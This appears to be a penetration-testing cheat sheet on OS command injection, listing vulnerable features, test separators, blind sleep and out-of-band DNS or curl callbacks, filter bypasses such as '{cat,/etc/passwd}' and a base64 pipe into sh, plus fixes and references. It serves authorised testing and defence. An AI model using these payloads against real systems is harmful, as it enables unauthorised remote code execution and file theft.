# ⚙️ OS Command Injection

## What it is
User input reaches a shell/OS command. Leads to RCE.

## Where to look
Features that shell out: ping/traceroute/DNS tools, file conversion (ImageMagick, ffmpeg, LibreOffice, Ghostscript, pandoc), backup/archive, git operations, PDF tooling, "export", anything calling `exec`, `system`, `popen`, `child_process`, backticks, `Runtime.exec`.

## How to test
Use **time-based / out-of-band** proof — don't run destructive commands.
- Separators: `;`, `|`, `||`, `&&`, `&`, newline `%0a`, `$(...)`, backticks
- Blind time test: `; sleep 5`, `| sleep 5`, `$(sleep 5)` → measure delay
- OOB confirmation (best for blind): `; nslookup <id>.oob.interactsh-host`, `curl http://<oob>`
- Argument injection (no shell, but you control argv): e.g. passing extra flags to the called binary (`--output`, `-o`, `@file`) can read/write files even without a classic metacharacter.

Keep proof harmless: `id`, `hostname`, `whoami`, or a DNS callback. Note impact, stop.

## Bypasses
- Spaces blocked: `${IFS}`, `{cat,/etc/passwd}`, `<`, tab
- Keyword filters: `c''at`, `c\at`, `/???/??t`, variable expansion
- Encoding: base64 then `|base64 -d|sh`

## Impact
RCE → full host compromise. Critical. (Respect scope: `id` + hostname is enough.)

## Fix
Avoid shelling out; use native libraries/APIs. If unavoidable: pass args as an array (no shell), strict allow-list, no string concatenation, drop privileges.

## References
- [PortSwigger OS command injection](https://portswigger.net/web-security/os-command-injection)
- [PayloadsAllTheThings: Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection)
- Argument injection: [GTFOBins](https://gtfobins.github.io/)
